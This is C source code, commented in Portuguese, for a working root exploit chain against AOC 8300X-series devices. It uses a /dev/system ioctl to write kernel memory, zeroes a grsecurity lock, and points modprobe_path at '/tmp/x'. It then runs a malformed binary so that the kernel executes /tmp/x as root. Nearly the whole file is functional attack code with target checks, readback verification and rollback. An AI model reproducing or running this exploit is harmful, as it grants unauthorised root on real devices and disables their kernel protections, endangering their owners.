/* aocroot.c - executa a cadeia de root nos AOC 8300X (8308X/8309X),
 *  0) valida build/kernel/modelo contra a tabela de alvos (aoc_target.h);
 *  1) confere pre-requisitos (/tmp/x e /tmp/appx/trig executaveis);
 *  2) le modprobe_path/grsec_lock atuais e valida a sanidade;
 *  3) zera grsec_lock via /dev/system (confere retorno do ioctl + readback);
 *  4) grava "/tmp/x" em modprobe_path (confere retorno + readback; restaura em erro);
 *  5) executa /tmp/appx/trig (binfmt desconhecido) -> request_module ->
 *     /tmp/x como root.
 * Deve rodar como uid 501 (u501sh) e os arquivos /tmp/x e /tmp/appx/trig
 * precisam existir antes. Qualquer falha de gating/ioctl aborta sem root. */
#include <stdio.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include "aoc_poc.h"
#include "aoc_target.h"

static int restore_state(int fd, const aoc_target_t *t, const char *old_mp, size_t old_mp_len, uint32_t old_lock) {
    int ok = 1;
    if (old_mp && old_mp_len) {
        if (aoc_kwrite(fd, t->modprobe_path, old_mp, (uint32_t)old_mp_len) != 0) ok = 0;
    }
    if (old_lock != 0) {
        if (aoc_kwrite(fd, t->grsec_lock, &old_lock, sizeof(old_lock)) != 0) ok = 0;
    }
    return ok;
}

int main(int argc, char **argv) {
    aoc_target_t t;
    char why[256];
    if (!aoc_detect_target(&t, why, sizeof(why))) {
        fprintf(stderr, "TARGET FAIL: %s\n", why);
        return 2;
    }
    fprintf(stderr, "TARGET ok id=%s build=%s model=%s/%s kernel=%s\n",
            t.id, t.build, t.model_number, t.model_name, t.kernel);
    if (argc > 1 && strcmp(argv[1], "--check") == 0) return 0;

    if (access("/tmp/x", X_OK) != 0) {
        fprintf(stderr, "/tmp/x ausente ou sem permissao de execucao (errno=%d)\n", errno);
        return 3;
    }
    if (access("/tmp/appx/trig", X_OK) != 0) {
        fprintf(stderr, "/tmp/appx/trig ausente ou sem permissao de execucao (errno=%d)\n", errno);
        return 3;
    }

    int fd = aoc_open_system();
    if (fd < 0) { perror("open /dev/system"); return 1; }

    char old_mp[128];
    memset(old_mp, 0, sizeof(old_mp));
    if (aoc_kread(fd, t.modprobe_path, old_mp, sizeof(old_mp) - 1) != 0) {
        fprintf(stderr, "READ modprobe_path falhou rc=-1 errno=%d\n", errno);
        close(fd);
        return 4;
    }
    old_mp[sizeof(old_mp) - 1] = '\0';
    if (old_mp[0] != '/' || memchr(old_mp, '\0', sizeof(old_mp)) == NULL) {
        fprintf(stderr, "READ modprobe_path invalido ('%s'); offset/ioctl inesperado\n", old_mp);
        close(fd);
        return 4;
    }
    size_t old_mp_len = strnlen(old_mp, sizeof(old_mp) - 1) + 1;
    if (old_mp_len < 2 || old_mp_len > sizeof(old_mp)) {
        fprintf(stderr, "READ modprobe_path tamanho invalido=%u\n", (unsigned)old_mp_len);
        close(fd);
        return 4;
    }
    fprintf(stderr, "modprobe_path before='%s'\n", old_mp);

    uint32_t old_lock = 0;
    if (aoc_kread(fd, t.grsec_lock, &old_lock, sizeof(old_lock)) != 0) {
        fprintf(stderr, "READ grsec_lock falhou rc=-1 errno=%d\n", errno);
        close(fd);
        return 4;
    }
    if (old_lock > 1U) {
        fprintf(stderr, "READ grsec_lock invalido=%u; offset/ioctl inesperado\n", old_lock);
        close(fd);
        return 4;
    }
    fprintf(stderr, "grsec_lock before=%u\n", old_lock);

    uint32_t zero = 0;
    int rc = aoc_kwrite(fd, t.grsec_lock, &zero, sizeof(zero));
    fprintf(stderr, "grsec_lock=0 rc=%d errno=%d\n", rc, errno);
    if (rc != 0) {
        close(fd);
        return 5;
    }
    uint32_t lock_after = ~0U;
    if (aoc_kread(fd, t.grsec_lock, &lock_after, sizeof(lock_after)) != 0 || lock_after != 0) {
        fprintf(stderr, "VERIFY grsec_lock falhou after=%u errno=%d\n", lock_after, errno);
        restore_state(fd, &t, old_mp, old_mp_len, old_lock);
        close(fd);
        return 5;
    }

    const char path[] = "/tmp/x";
    rc = aoc_kwrite(fd, t.modprobe_path, path, sizeof(path));
    fprintf(stderr, "modprobe_path=/tmp/x rc=%d errno=%d\n", rc, errno);
    if (rc != 0) {
        restore_state(fd, &t, old_mp, old_mp_len, old_lock);
        close(fd);
        return 6;
    }
    char chk[sizeof(path)];
    memset(chk, 0, sizeof(chk));
    if (aoc_kread(fd, t.modprobe_path, chk, sizeof(chk)) != 0 ||
        memcmp(chk, path, sizeof(path)) != 0) {
        fprintf(stderr, "VERIFY modprobe_path falhou; restaurando estado anterior\n");
        restore_state(fd, &t, old_mp, old_mp_len, old_lock);
        close(fd);
        return 6;
    }
    fprintf(stderr, "modprobe_path after='%s' (verified)\n", chk);
    close(fd);

    fprintf(stderr, "trigger modprobe\n");
    pid_t p = fork();
    if (p == 0) {
        execl("/tmp/appx/trig", "trig", (char *)NULL);
        _exit(1);
    }
    if (p > 0) waitpid(p, NULL, 0);
    return 0;
}
